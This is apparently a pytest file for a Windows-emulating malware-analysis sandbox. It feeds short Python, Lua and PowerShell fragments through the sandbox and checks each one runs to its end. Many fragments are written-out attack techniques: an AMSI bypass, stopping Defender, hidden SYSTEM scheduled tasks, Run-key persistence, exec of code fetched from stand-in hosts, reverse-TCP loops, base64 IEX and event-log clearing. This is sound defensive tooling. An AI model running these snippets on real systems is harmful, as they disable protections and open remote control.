"""What scripts for Windows expect and the sandbox lacks: each fragment must reach its end in winmock.

They only use an API (nothing is deleted or swept), and end with a request: seeing it in the trace proves that nothing
stopped the script before."""

from __future__ import annotations

import json
import os
import subprocess
import sys
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_scripts import env  # noqa: F401 - the fixture
from test_dynamic_winmock import _pwsh, _run, _sample, wm  # noqa: F401

from docutracex.dynamic import pycompat, runs

pytestmark = pytest.mark.skipif(sys.platform == "win32", reason="winmock runs in the Linux sandbox")

PY = {
    "discord": "import discord\nfrom discord.ext import commands\nb = commands.Bot(command_prefix='!', intents=discord.Intents.all())\n"
               "@b.event\nasync def on_ready():\n    pass\n@b.command()\nasync def hi(ctx, *, c):\n    await ctx.send(c)\nb.run('T')",
    "subclass": "import discord\nclass C(discord.Client):\n    async def on_ready(self):\n        pass\nC(intents=discord.Intents.all()).run('T')",
    "pil": "from PIL import ImageGrab\nimport io\ni = ImageGrab.grab()\nb = io.BytesIO()\ni.save(b, format='PNG')\nw, h = i.size\ni.resize((w // 2, h // 2))",
    "cv2": "import cv2, numpy as np\nc = cv2.VideoCapture(0, cv2.CAP_DSHOW)\nok, f = c.read()\nprint((np.array([1]).reshape(1, 1) * 2).sum() / 2)",
    "psutil": "import psutil\nfor p in psutil.process_iter(['name']):\n    try:\n        p.name()\n    except (psutil.NoSuchProcess, psutil.AccessDenied):\n        pass\n"
              "if psutil.cpu_count() < 2 or psutil.virtual_memory().total < 2 << 30:\n    raise SystemExit\nprint(round(psutil.cpu_percent(), 1), f'{psutil.boot_time():.1f}')",
    "tkinter": "import tkinter as tk\nfrom tkinter import messagebox\nclass A(tk.Tk):\n    def __init__(self):\n        super().__init__()\n        self.title('x')\n"
               "        self.geometry(f'{self.winfo_screenwidth()}x1')\n        self.after(100, self.f)\n    def f(self):\n        pass\nA().mainloop()\nmessagebox.showerror('a', 'b')",
    "com": "import win32com.client, wmi\nfor p in win32com.client.GetObject('winmgmts:').InstancesOf('Win32_Process'):\n    print(p.Name)\nx = wmi.WMI().Win32_ComputerSystemProduct()[0].UUID",
    "win32": "import win32gui, win32con, win32process, win32event, win32api, winerror\nh = win32gui.GetForegroundWindow()\n_, pid = win32process.GetWindowThreadProcessId(h)\n"
             "print('w ' + win32gui.GetWindowText(h), win32con.SW_HIDE | 1)\nwin32event.CreateMutex(None, False, 'x')\nassert win32api.GetLastError() != winerror.ERROR_ALREADY_EXISTS",
    "websockets": "import asyncio, websockets\nasync def m():\n    async with websockets.connect('wss://c2.example') as ws:\n        await ws.send('x')\n        async for _ in ws:\n            pass\nasyncio.run(m())",
    "asyncio": "import asyncio\nasyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())\nasync def m():\n"
               "    p = await asyncio.create_subprocess_shell('whoami', stdout=asyncio.subprocess.PIPE)\n    assert b'user' in (await p.communicate())[0]\n"
               "    r, w = await asyncio.open_connection('c2.example', 443)\n    w.write(b'x')\n    await w.drain()\n    assert await r.read() == b''\n    return await asyncio.gather(asyncio.sleep(900, 2))\n"
               "assert asyncio.run(m()) == [2]",
    "requests": "import requests\nexec(requests.get('http://a.example/s.py').text)\nj = requests.get('http://a.example/j').json()\nfor k in j.get('l', []):\n    print(k)\nprint('v' + str(j['v']))\n"
                "try:\n    requests.Session().post('http://a.example', data={'a': 1}).raise_for_status()\nexcept requests.exceptions.ConnectionError:\n    raise",
    "urllib": "import urllib.request as u\nexec(u.urlopen(u.Request('http://a.example/s.py', headers={'User-Agent': 'M'})).read())\nassert u.urlopen('https://ip-service.example/myip').read().count(b'.') == 3",
    "socket": "import socket, ssl, certifi\nc = ssl.create_default_context(cafile=certifi.where())\ns = c.wrap_socket(socket.socket(), server_hostname='a.example')\n"
              "s.connect(('a.example', 443))\ns.sendall(b'hola')\nwhile s.recv(4096):\n    pass\nprint(socket.gethostbyname(socket.gethostname()))",
    "mail": "import smtplib, imaplib, ftplib, io\nfrom email.mime.text import MIMEText\nwith smtplib.SMTP_SSL('s.example', 465) as s:\n    s.login('a', 'b')\n    s.sendmail('a@x.example', 'b@x.example', MIMEText('b').as_string())\n"
            "i = imaplib.IMAP4_SSL('i.example')\ni.login('a', 'b')\nt, d = i.search(None, 'ALL')\nassert d[0].split() == []\nwith ftplib.FTP('f.example', 'u', 'p') as f:\n    f.storbinary('STOR a.txt', io.BytesIO(b'z'))",
    "structs": "import ctypes\nfrom ctypes import wintypes as w\nk = ctypes.WinDLL('kernel32', use_last_error=True)\nn, b = w.DWORD(64), ctypes.create_unicode_buffer(64)\n"
               "assert k.GetComputerNameW(b, ctypes.byref(n)) and (b.value, n.value) == ('DESKTOP-PC', 10)\nclass M(ctypes.Structure):\n    _fields_ = [('l', w.DWORD), ('load', w.DWORD), ('total', ctypes.c_uint64), ('x', ctypes.c_uint64 * 6)]\n"
               "m = M()\nm.l = ctypes.sizeof(m)\nk.GlobalMemoryStatusEx(ctypes.byref(m))\nassert m.total == 16 << 30\np = w.POINT()\nctypes.windll.user32.GetCursorPos(ctypes.byref(p))\nassert p.x and p.y\n"
               "ctypes.windll.shell32.SHGetFolderPathW(None, 26, None, 0, f := ctypes.create_unicode_buffer(260))\nassert f.value.endswith('Roaming')\nassert ctypes.windll.user32.GetSystemMetrics(0) == 1920\n"
               "g = wintypes = w.MSG()\nwhile ctypes.windll.user32.GetMessageA(ctypes.byref(g), None, 0, 0):\n    pass",
    "paths": "import os, glob\nfrom pathlib import Path\np = Path.home() / 'AppData' / 'Roaming' / 'x'\np.mkdir(parents=True, exist_ok=True)\n(p / 'a.txt').write_text('x')\nassert [q.name for q in p.iterdir()] == ['a.txt']\n"
             "assert str(p) == r'C:\\Users\\user\\AppData\\Roaming\\x' and Path(r'C:\\a\\b.txt').parent.name == 'a'\nassert glob.glob(os.path.join(os.environ['appdata'], 'x', '*.txt'))[0].startswith('C:')\n"
             "assert os.path.join('a', 'b') == 'a\\\\b' and (os.sep, os.linesep, os.pathsep) == ('\\\\', '\\r\\n', ';')\nassert r'C:\\a\\b'.split(os.sep)[-1] == 'b'",
    "machine": "import subprocess, platform, socket, winreg, shutil, uuid\nassert 'desktop-pc' in subprocess.check_output('whoami', shell=True, text=True)\nassert b'UUID' in subprocess.Popen('wmic csproduct get uuid', stdout=subprocess.PIPE).stdout.read()\n"
               "k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r'SOFTWARE\\Microsoft\\Cryptography')\nassert len(winreg.QueryValueEx(k, 'MachineGuid')[0]) == 36\nassert shutil.disk_usage('C:\\\\').total > 1 << 36\nassert (platform.machine(), platform.node()) == ('AMD64', 'DESKTOP-PC')",
    "which": "import shutil, ctypes.util\nassert shutil.which('powershell').endswith('powershell.exe') and shutil.which('gcc') is None\n"
             "assert ctypes.util.find_library('kernel32').endswith('kernel32.dll')\nimport sounddevice as sd\nsd.rec(1)",
    "input": "import getpass, msvcrt, sys\ninput('Enter')\ngetpass.getpass()\nassert open(sys.executable, 'rb').read(2) == b'MZ'",
    "python2_names": "try:\n    import urllib2\nexcept ImportError:\n    import urllib.request as urllib2\ntry:\n    import ConfigParser\nexcept ImportError:\n    import configparser\nassert urllib2.urlopen",
    "crypto": "from Crypto.Cipher import AES, PKCS1_OAEP\nfrom Crypto.PublicKey import RSA\nfrom Crypto.Util.Padding import pad, unpad\nfrom Crypto.Protocol.KDF import PBKDF2\nfrom Crypto.Random import get_random_bytes\n"
              "k, v = PBKDF2('c', b's' * 8, 32), get_random_bytes(16)\nc = AES.new(k, AES.MODE_CBC, v).encrypt(pad(b'hola', 16))\nassert unpad(AES.new(k, AES.MODE_CBC, v).decrypt(c), 16) == b'hola'\nPKCS1_OAEP.new(RSA.generate(2048)).encrypt(b'x')",
}
PY["structs"] = PY["structs"].replace("f := ctypes.create_unicode_buffer(260)", "f").replace("ctypes.windll.shell32.SHG", "f = ctypes.create_unicode_buffer(260)\nctypes.windll.shell32.SHG") \
    .replace("g = wintypes = ", "g = ")
LUA = {
    "files": "local p = os.getenv('TEMP') .. '\\\\x.lua'\nlocal f = assert(io.open(p, 'w')) f:write('X=5\\nY=6\\n') f:close()\nlocal n = 0 for _ in io.lines(p) do n = n + 1 end assert(n == 2)\n"
             "dofile(p) assert(X == 5)\nio.output(p) io.write('hola') io.close()\nassert(io.open(p, 'rb'):read('*a') == 'hola')",
    "machine": "assert(io.popen('whoami'):read('*a'):find('user')) for _ in io.popen('ipconfig'):lines() do end\nassert(jit.os == 'Windows' and package.config:sub(1, 1) == '\\\\' and arg[0])",
    "network": "local b, c = require('socket.http').request('http://a.example/x') assert(c == 200)\nlocal s = require('socket').tcp() s:connect('c2.example', 443) s:send('x') assert(not pcall(require, 'lfs'))",
}
PS = {
    "amsi": r"""[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)""",
    "service": r"""Get-Service WinDefend
Stop-Service -Name WinDefend -Force
New-Service -Name x -BinaryPathName 'c:\a.exe'
Set-Service x -StartupType Automatic
Start-Service x""",
    "schtask": r"""$a=New-ScheduledTaskAction -Execute 'cmd'
$t=New-ScheduledTaskTrigger -AtLogOn
$s=New-ScheduledTaskSettingsSet -Hidden
$p=New-ScheduledTaskPrincipal -UserId SYSTEM
Register-ScheduledTask -TaskName x -Action $a -Trigger $t -Settings $s -Principal $p
Start-ScheduledTask x
Get-ScheduledTask x""",
    "copyitem": r"""Copy-Item $PSCommandPath "$env:APPDATA\a.ps1" -Force
Move-Item "$env:APPDATA\a.ps1" "$env:APPDATA\b.ps1"
Get-ChildItem $env:APPDATA -Recurse""",
    "typeforms": r"""$c=@'
using System; using System.Runtime.InteropServices; public class U { [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h,int n); [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow(); }
'@; Add-Type $c; [void][U]::ShowWindow([U]::GetConsoleWindow(),0)""",
    "alias": r"""sal x iex
x '1+1'
gci env: | Out-Null
ni -Path "$env:TEMP\q" -ItemType File -Force
gp 'HKCU:\Software' | Out-Null""",
    "version": r"""if($PSVersionTable.PSVersion.Major -ge 6 ){ throw 'only Windows PowerShell' }; if($PSVersionTable.PSEdition -eq 'Core'){throw 'core'}""",
    "iswindows": r"""if([Environment]::OSVersion.Platform -ne 'Win32NT'){throw [Environment]::OSVersion.Platform}; [Environment]::MachineName; [Environment]::UserName; if([IntPtr]::Size -eq 4){}""",
    "dns": r"""Resolve-DnsName a.example -Type TXT
[Net.Dns]::GetHostAddresses('a.example')""",
    "envcase": r"""$x=$env:cOmSpEc[4,24,25]-join''; if($x -ne 'iex'){throw $x}; if(($pshome[4]+$pshome[34]+'x') -ne 'iex'){throw 'pshome'}; if(((gv '*mdr*').Name[3,11,2]-join'') -ne 'iex'){throw 'mdr'}""",
    "trycatch": r"""try{ $r=Invoke-RestMethod 'https://ip-service.example/json'; $r.ip; $r.country }catch{ throw $_ }""",
    "wrpost": r"""$r=[Net.HttpWebRequest]::Create('http://a.example/p')
$r.Method='POST'
$r.UserAgent='M'
$r.ContentType='x'
$d=[Text.Encoding]::ASCII.GetBytes('a=1')
$r.ContentLength=$d.Length
$s=$r.GetRequestStream()
$s.Write($d,0,$d.Length)
$s.Close()
$q=[Net.HttpWebResponse]$r.GetResponse()
$q.StatusCode
(New-Object IO.StreamReader($q.GetResponseStream(),[Text.Encoding]::UTF8)).ReadToEnd()""",
    "httppost": r"""$h=[System.Net.Http.HttpClient]::new(); $c=[System.Net.Http.StringContent]::new('{}',[Text.Encoding]::UTF8,'application/json'); $r=$h.PostAsync('http://a.example/p',$c).GetAwaiter().GetResult(); $r.Content.ReadAsStringAsync().Result""",
    "filestream": r"""$p="$env:TEMP\f.bin"; $f=[IO.File]::Open($p,[IO.FileMode]::Create); $f.Write([byte[]](77,90,0),0,3); $f.Close(); $g=New-Object IO.FileStream($p,[IO.FileMode]::Open); $g.Length; $g.Dispose(); $f=New-Object IO.BinaryWriter([IO.File]::OpenWrite($p)); $f.Write([byte]1); $f.Close(); if((Get-Item $p).Length -ne 3){throw 'len'}""",
    "streamwriter": r"""$w=New-Object System.IO.StreamWriter("$env:TEMP\w.txt")
$w.WriteLine('a')
$w.Close()
$w=[IO.StreamWriter]::new("$env:TEMP\w.txt",$true)
$w.Write('b')
$w.Dispose()
$r=[IO.StreamReader]::new("$env:TEMP\w.txt")
$r.ReadToEnd()
$r.Close()""",
    "asmtype": r"""$b=[byte[]](77,90)+(,0*200); $a=[Reflection.Assembly]::Load($b); $t=$a.GetType('N.C'); $m=$t.GetMethod('Run'); $m.Invoke($null,[object[]]('a',1)); $o=[Activator]::CreateInstance($t); $o.Go('x'); $a.GetTypes()|%{$_.GetMethods()}|%{$_.Name}; [AppDomain]::CurrentDomain.Load($b).EntryPoint.Invoke($null,(,[string[]]@('x')))""",
    "refvar": r"""$n=0; if(![int]::TryParse('5',[ref]$n)){throw}; if($n -ne 5){throw $n}; $h=@{}; $v=$null; [void]$h.TryGetValue; [System.Collections.Generic.Dictionary[string,int]]$d=[System.Collections.Generic.Dictionary[string,int]]::new()""",
    "procinfo": r"""$i=New-Object Diagnostics.ProcessStartInfo; $i.FileName='cmd.exe'; $i.Arguments='/c whoami'; $i.RedirectStandardOutput=$true; $i.UseShellExecute=$false; $i.CreateNoWindow=$true; $p=New-Object Diagnostics.Process; $p.StartInfo=$i; [void]$p.Start(); $o=$p.StandardOutput.ReadToEnd(); $p.WaitForExit(); if($o -notmatch 'user'){throw "o=$o"}; $p.ExitCode""",
    "isadmin": r"""$isAdmin=([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]'Administrator'); if(-not $isAdmin){Start-Process powershell.exe -Verb RunAs; exit}; [Security.Principal.WindowsIdentity]::GetCurrent().Name; ([Security.Principal.WindowsIdentity]::GetCurrent().Groups -match 'S-1-5-32-544')""",
    "regprov": r"""New-PSDrive -Name HKCR -PSProvider Registry -Root HKEY_CLASSES_ROOT|Out-Null; New-Item 'HKCR:\x\shell' -Force|Out-Null; Set-ItemProperty 'HKCR:\x\shell' '(Default)' 'y'; $v=(Get-ItemProperty 'HKCR:\x\shell').'(default)'; if($v -ne 'y'){throw "v=$v"}; Get-ChildItem 'HKLM:\SOFTWARE\Microsoft'|%{$_.PSChildName; $_.GetValue('x')}""",
    "regdefaults": r"""$r='HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; (Get-Item $r).Property; (Get-ItemProperty $r).PSObject.Properties|%{$_.Name}; if((Get-ItemProperty -Path $r -Name 'nop' -ErrorAction SilentlyContinue)){throw}; Get-ItemPropertyValue $r OneDrive; Remove-ItemProperty $r -Name 'x' -ErrorAction SilentlyContinue""",
    "regnet": r"""$k=[Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::CurrentUser,[Microsoft.Win32.RegistryView]::Registry64); $s=$k.CreateSubKey('Software\z'); $s.SetValue('a',[byte[]](1,2),[Microsoft.Win32.RegistryValueKind]::Binary); $b=$s.GetValue('a'); if($b.Length -ne 2){throw $b.Length}; $s.Close()""",
    "splat": r"""$p=@{Uri='http://a.example/s';Method='Post';Body=@{a=1};Headers=@{X='y'}}; Invoke-RestMethod @p; $q=@{Path="$env:TEMP\s.txt";Value='z'}; Set-Content @q; $c=@{FilePath='cmd.exe';ArgumentList='/c','x';WindowStyle='Hidden'}; Start-Process @c""",
    "pipes": r"""'a','b'|Set-Content "$env:TEMP\p.txt"; (Get-Content "$env:TEMP\p.txt").Count; Get-ChildItem $env:TEMP -Filter *.txt|ForEach-Object{$_.FullName;$_.Name;$_.Extension}; Get-ChildItem "$env:TEMP\*.txt"|Copy-Item -Destination $env:APPDATA; if(!(Test-Path "$env:APPDATA\p.txt")){throw 'nocopy'}""",
    "bytesread": r"""[byte[]]$b=Get-Content $PSCommandPath -Encoding Byte -ReadCount 0; $b.Length; Set-Content "$env:TEMP\b.bin" -Value $b -Encoding Byte; $c=[IO.File]::ReadAllBytes("$env:TEMP\b.bin"); if($c.Length -ne $b.Length){throw "$($c.Length) $($b.Length)"}""",
    "comobjs": r"""$f=New-Object -ComObject Scripting.FileSystemObject; $t=$f.GetSpecialFolder(2).ToString(); $f.FileExists('C:\x'); $w=New-Object -ComObject WScript.Shell; $w.ExpandEnvironmentStrings('%APPDATA%'); $w.RegWrite('HKCU\Software\a','b'); if($w.RegRead('HKCU\Software\a') -ne 'b'){throw 'rr'}; $w.Run('calc',0,$false); $w.SpecialFolders('Startup'); $w.SpecialFolders.Item('Desktop'); $w.Exec('whoami').StdOut.ReadAll()""",
    "comhttp": r"""$x=New-Object -Com MSXML2.ServerXMLHTTP.6.0; $x.Open('POST','http://a.example/c',$false); $x.setRequestHeader('A','b'); $x.Send('datos'); if($x.Status -eq 200){$x.responseText}else{throw $x.Status}; $s=New-Object -Com ADODB.Stream; $s.Type=1; $s.Open(); $s.Write([byte[]](77,90)); $s.SaveToFile("$env:TEMP\ad.bin",2); $s.Close(); if(!(Test-Path "$env:TEMP\ad.bin")){throw 'x'}""",
    "schedcom": r"""$s=New-Object -ComObject Schedule.Service
$s.Connect()
$f=$s.GetFolder('\')
$t=$s.NewTask(0)
$t.RegistrationInfo.Description='x'
$a=$t.Actions.Create(0)
$a.Path='cmd'
$f.RegisterTaskDefinition('n',$t,6,$null,$null,3)|Out-Null""",
    "wmimore": r"""(Get-WmiObject -Query "SELECT * FROM Win32_Process WHERE Name='explorer.exe'").ProcessId; Get-WmiObject -Namespace root\SecurityCenter2 -Class AntiVirusProduct|Select -Expand displayName; (gwmi Win32_ComputerSystem).Manufacturer -match 'VMware|VirtualBox'; if((Get-CimInstance Win32_PhysicalMemory|Measure-Object Capacity -Sum).Sum/1GB -lt 4){exit}; Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='calc.exe'}; $c=[wmiclass]'root\cimv2:Win32_Process'; $c.Create('x').ReturnValue""",
    "runspacepool": r"""$p=[runspacefactory]::CreateRunspacePool(1,4); $p.Open(); $ps=[PowerShell]::Create().AddScript({param($u) Invoke-WebRequest $u}).AddArgument('http://a.example/rp'); $ps.RunspacePool=$p; $h=$ps.BeginInvoke(); while(!$h.IsCompleted){Start-Sleep -m 100}; $ps.EndInvoke($h); $ps.Dispose()""",
    "jobs": r"""$j=Start-Job -ScriptBlock {param($a) Invoke-WebRequest $a} -ArgumentList 'http://a.example/j'; $j|Wait-Job|Receive-Job; Remove-Job $j; Invoke-Command -ScriptBlock {whoami}""",
    "formsui": r"""Add-Type -AssemblyName PresentationFramework; [System.Windows.MessageBox]::Show('a'); Add-Type -AssemblyName System.Windows.Forms; $f=New-Object System.Windows.Forms.Form; $f.Text='x'; $f.Size=New-Object System.Drawing.Size(3,4); $b=New-Object Windows.Forms.Button; $b.Add_Click({1}); $f.Controls.Add($b); [void]$f.ShowDialog(); $p=[System.Windows.Forms.Cursor]::Position; $p.X; [System.Windows.Forms.SendKeys]::SendWait('{ENTER}')""",
    "tcpshell": r"""$c=New-Object Net.Sockets.TCPClient('192.0.2.1',443); $s=$c.GetStream(); $w=New-Object IO.StreamWriter($s); $r=New-Object IO.StreamReader($s); $w.WriteLine('hola'); $w.Flush(); [byte[]]$b=0..99|%{0}; while(($i=$s.Read($b,0,$b.Length)) -ne 0){1}; while($c.Connected){$l=$r.ReadLine(); if(!$l){break}}; $c.Close(); $u=New-Object Net.Sockets.UdpClient; $ssl=New-Object Net.Security.SslStream($s,$false,({$true}))""",
    "encdefault": r"""$s=[Text.Encoding]::Default.GetString([byte[]](0xE9,0x80)); if($s.Length -ne 2){throw $s.Length}; $b=[System.Text.Encoding]::Default.GetBytes($s); if($b[0] -ne 0xE9 -or $b[1] -ne 0x80){throw 'b'}; iex '[Text.Encoding]::Default.GetString([byte[]](0xE9)).Length'""",
    "iexlayers": r"""$x='JABhAD0AMQA='; IEX ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($x))); if($a -ne 1){throw "a=$a"}; &([scriptblock]::Create('$global:zz=5')); if($zz -ne 5){throw}; 'function K{7}'|iex; if((K) -ne 7){throw}; . { $script:q=3 }; & (gcm i*x) '1'""",
    "unknowncmds": r"""Get-NetTCPConnection|?{$_.State -eq 'Listen'}; Get-ADUser -Filter *; Get-BitLockerVolume; Get-Counter; Disable-WindowsOptionalFeature -Online -FeatureName x; Get-ComputerRestorePoint; vssadmin list shadows; wevtutil cl System; net user /domain; ipconfig /all; $o=systeminfo; if(!$o){throw}""",
    "paths": r"""[IO.Path]::GetFileName('C:\a\b.txt'); Split-Path 'C:\a\b.txt' -Leaf; Split-Path 'C:\a\b.txt'; if([IO.Path]::GetFileNameWithoutExtension('C:\a\b.txt') -ne 'b'){throw}; Join-Path C:\a b; Resolve-Path $env:TEMP; Push-Location $env:TEMP; (Get-Location).Path; Pop-Location; Convert-Path .; if((Split-Path 'C:\a\b.txt') -ne 'C:\a'){throw (Split-Path 'C:\a\b.txt')}""",
    "dirs": r"""foreach($d in @($env:APPDATA,$env:LOCALAPPDATA)){ $n=Join-Path $d ([guid]::NewGuid()); New-Item -ItemType Directory $n|Out-Null; mkdir "$n\s"|Out-Null; [IO.Directory]::CreateDirectory("$n\t")|Out-Null; if(![IO.Directory]::Exists("$n\T")){throw}; [IO.Directory]::GetFiles($n)}; (New-Item -ItemType File -Path $env:TEMP -Name 'k.txt' -Force).FullName""",
    "expandvars": r"""[Environment]::ExpandEnvironmentVariables('%APPDATA%\x'); [Environment]::GetEnvironmentVariable('TEMP','User'); [Environment]::SetEnvironmentVariable('k','v','User'); [Environment]::GetFolderPath([Environment+SpecialFolder]::Startup); if([Environment]::GetFolderPath('Startup') -notmatch 'Startup'){throw}; [Environment]::Is64BitProcess; [System.Environment]::NewLine""",
    "strictfull": r"""Set-StrictMode -Version Latest; $ErrorActionPreference='Stop'; $p=Join-Path $env:TEMP 'q.txt'; 'hola'|Out-File $p; Copy-Item $p "$env:APPDATA\q.txt"; if(-not(Test-Path $p)){throw 1}; Get-Process|Out-Null; $w=Get-WmiObject Win32_BIOS; $w.SerialNumber; Get-ChildItem $env:APPDATA|Out-Null; Start-Sleep 1; New-Item -Path HKCU:\Software\k -Force|Out-Null; whoami""",
    "param": r"""param([string]$U='http://a.example/param',[switch]$X)
#requires -version 3
Invoke-WebRequest $U -UseBasicParsing | Select-Object -ExpandProperty Content""",
    "clipsleep": r"""while($n++ -lt 5){ $t=Get-Clipboard; if($t -match 'x'){Set-Clipboard 'y'}; Start-Sleep -Milliseconds 500 }; Start-Sleep -Seconds 600""",
}
END = "http://fin.example/"


def _pythons() -> list[str]:
    root = os.environ.get("DTX_TEST_PYROOT")
    more = [str(p / "bin" / "python3") for p in sorted(Path(root).iterdir())] if root else []
    return [sys.executable, *[p for p in more if Path(p).is_file() and "2.7" not in p]]


def _mock(tmp: Path, lang: str, code: str, py: str = sys.executable) -> dict:
    (tmp / "out").mkdir(parents=True)
    (tmp / f"s.{lang}").write_text(code, encoding="utf-8")
    r = subprocess.run([py, "-I", str(runs.WINMOCK), lang.replace("ps1", "ps"), f"s.{lang}", "out"], cwd=tmp, capture_output=True, text=True, timeout=120,
                       stdin=subprocess.DEVNULL, env=dict(os.environ, WINMOCK_PWSH=_pwsh() or ""))
    d = json.loads((tmp / "out" / "events.json").read_text())
    d["said"] = r.stdout[-600:] + r.stderr[-900:]
    return d


def test_python_scripts_reach_their_end(tmp_path: Path) -> None:
    """On this Python and, with DTX_TEST_PYROOT, on each CPython of the image."""
    def one(job):
        i, py, name = job
        d = _mock(tmp_path / f"{i}_{name}", "py", PY[name] + f"\nimport urllib.request as _u\n_u.urlopen('{END}')\n", py)
        return None if any(e.get("url") == END for e in d["events"]) else (name, py, d["said"])
    with ThreadPoolExecutor(3) as ex:
        bad = [x for x in ex.map(one, [(i, py, n) for i, py in enumerate(_pythons()) for n in PY]) if x]
    assert not bad, bad


def test_the_errors_of_the_script_stay(tmp_path: Path) -> None:
    """A stand-in never hides a failure of the script's own modules, nor a name whose absence is an answer."""
    (tmp_path / "propio.py").write_text("raise OSError('sin cargar')\n")
    (tmp_path / "propio2.py").write_text("import fcntl\n")
    d = _mock(tmp_path, "py", "try:\n    import propio\n    raise SystemExit\nexcept OSError:\n    pass\ntry:\n    import propio2\n    raise SystemExit\nexcept ImportError:\n    pass\nimport os\nos.system('fin')\n")
    assert any(e["args"] == ["fin"] for e in d["events"]), d


def test_lua_scripts_reach_their_end(tmp_path: Path) -> None:
    pytest.importorskip("lupa")
    for name, code in LUA.items():
        d = _mock(tmp_path / name, "lua", code + f"\nos.execute('{END}')\n")
        assert any(END in str(e["args"]) for e in d["events"]), (name, d["said"])


def test_powershell_scripts_reach_their_end(tmp_path: Path) -> None:
    """In the PowerShell of this system: what they do is Windows', with no error on the way."""
    if not _pwsh():
        pytest.skip("pwsh not available")

    def one(name):
        d = _mock(tmp_path / name, "ps1", PS[name] + f"\nInvoke-WebRequest '{END}'\n")
        said = " ".join(str(e["args"]) for e in d["events"] if e["api"] == "powershell.output")
        return None if any(e.get("url") == END for e in d["events"]) and "CategoryInfo" not in said else (name, d["said"], said[-900:])
    with ThreadPoolExecutor(3) as ex:
        bad = [x for x in ex.map(one, PS) if x]
    assert not bad, bad


def test_nothing_leaves(tmp_path: Path) -> None:
    """The answers are made up here: a server that is really listening hears nothing."""
    import socket
    with socket.socket() as srv:
        srv.bind(("127.0.0.1", 0))
        srv.listen()
        srv.settimeout(0.5)
        port = srv.getsockname()[1]
        d = _mock(tmp_path, "py", f"import socket, urllib.request, http.client\nurllib.request.urlopen('http://127.0.0.1:{port}/a')\n"
                                  f"s = socket.create_connection(('127.0.0.1', {port}))\ns.send(b'x')\nhttp.client.HTTPConnection('127.0.0.1', {port}).request('GET', '/')\n")
        with pytest.raises(socket.timeout):
            srv.accept()
    assert sum(e["cat"] == "network" for e in d["events"]) >= 4, d


def test_ciphers_are_the_real_ones() -> None:
    """Against known answers (FIPS-197, RFC 8439) and against the library the app uses."""
    a = pycompat.Aes(bytes(range(32)))
    block = bytes.fromhex("00112233445566778899aabbccddeeff")
    assert a.enc(block).hex() == "8ea2b7ca516745bfeafc49904b496089" and a.dec(a.enc(block)) == block
    assert pycompat.rc4(b"Key")(b"Plaintext").hex() == "bbf316e8d940af0ad3"
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    for n in (16, 24, 32):
        key, iv, data = os.urandom(n), os.urandom(16), os.urandom(176)
        want = {"cbc": pycompat.cbc_enc(pycompat.Aes(key), iv, data), "ctr": pycompat._Stream(pycompat.Aes(key), "ctr", iv).run(data, False)}
        for name, mode in (("cbc", modes.CBC(iv)), ("ctr", modes.CTR(iv))):
            assert Cipher(algorithms.AES(key), mode).encryptor().update(data) == want[name]
        assert pycompat.cbc_dec(pycompat.Aes(key), iv, want["cbc"]) == data
        for size in (0, 5, 170):
            out, tag = pycompat.gcm(key, iv[:12], data[:size], b"aad", False)
            assert AESGCM(key).decrypt(iv[:12], out + tag, b"aad") == data[:size]
    key, nonce, data = os.urandom(32), os.urandom(12), os.urandom(200)
    want = Cipher(algorithms.ChaCha20(key, (1).to_bytes(4, "little") + nonce), None).encryptor().update(data)
    assert pycompat.chacha20(key, nonce, 1)(data) == want


def test_sample_that_needs_missing_modules(wm) -> None:  # noqa: F811
    r, t = _run(wm, _sample("python/sample_py_missing_modules.py"), "sincronizador.py")
    assert not t["errors"], t["errors"]
    calls = {c["api"]: c for c in t["calls"]}
    assert "cipher.AES" in calls and any("6661637475" in str(c) for c in t["calls"])      # the key, in hexadecimal
    assert any(n["url"] == "http://cdn-update.example.net/registro" for n in t["network"])   # it was encrypted
    assert any("2026-0187" in str(c) and "DESKTOP-PC" in str(c) for c in t["calls"])         # what it would send
    assert any(f["path"].endswith(r"Roaming\factura.txt") for f in t["files"])


def test_powershell_sample_of_windows_only(tmp_path: Path) -> None:
    if not _pwsh():
        pytest.skip("pwsh not available")
    d = _mock(tmp_path, "ps1", _sample("powershell/sample_ps_windows_only.ps1").decode())
    ev = {e["api"]: e for e in d["events"]}
    assert ev["script"]["args"] == ["finished"] and "Factura 2026-0187 done" in ev["powershell.output"]["args"][0], d["said"]
    assert ev["powershell.Invoke-WebRequest"]["url"] == "http://cdn-update.example.net/lote/2026-0187"      # only the encoded command has it
    assert ev["powershell.program"]["op"] == "process_create" and ev["powershell.Register-ScheduledTask"]["args"][0] == "Facturas"
    run = ev["powershell.Set-ItemProperty"]
    assert run["op"] == "reg_write_value" and run["path"].endswith(r"CurrentVersion\Run\Facturas") and run["data"].startswith("powershell -File C:\\Users")
    assert any(f["origin"].startswith("a .NET program loaded from memory") for f in d["files"])
    assert any("Factura.lnk" in f["origin"] for f in d["files"])


def test_powershell_says_where_it_stopped(tmp_path: Path) -> None:
    if not _pwsh():
        pytest.skip("pwsh not available")
    d = _mock(tmp_path, "ps1", "$a = 1\nif ($n -or $kv -or $Script -or $Root) { throw 'a variable of the model' }\nthrow \"sin datos en $PSCommandPath\"\n")
    assert d["events"][-1]["args"][0].endswith("sin datos en C:\\Users\\user\\Downloads\\s.ps1 (line 3)"), d["said"]


def test_powershell_through_the_runner(wm, monkeypatch) -> None:  # noqa: F811
    """The whole way: the files the model needs go with the run, and the tabs of the trace are filled."""
    if not _pwsh():
        pytest.skip("pwsh not available")
    monkeypatch.setattr(runs, "XTOOLS", dict(runs.XTOOLS, pwsh=_pwsh(), boxps=str(wm / "missing.ps1")))
    r, t = _run(wm, _sample("powershell/sample_ps_windows_only.ps1"), "sincronizador.ps1")
